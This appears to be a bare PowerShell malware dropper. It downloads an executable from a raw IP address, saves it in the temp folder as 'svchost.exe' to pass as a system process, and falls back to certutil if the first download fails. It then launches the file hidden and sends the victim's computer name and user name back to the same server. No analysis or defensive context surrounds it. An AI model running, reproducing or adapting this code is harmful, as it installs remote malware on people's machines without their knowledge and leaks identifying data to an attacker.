$u="http://149.104.111.71/nw.exe"
$t="$env:TEMP\svchost.exe"
try{iwr $u -OutFile $t -UseBasicParsing}catch{certutil -urlcache -split -f $u $t}
if((Test-Path $t)-and((Get-Item $t).Length -gt 300000)){Start-Process $t "--bypass" -WindowStyle Hidden}
try{iwr ("http://149.104.111.71/hit?h="+$env:COMPUTERNAME+"&u="+$env:USERNAME) -UseBasicParsing}catch{}
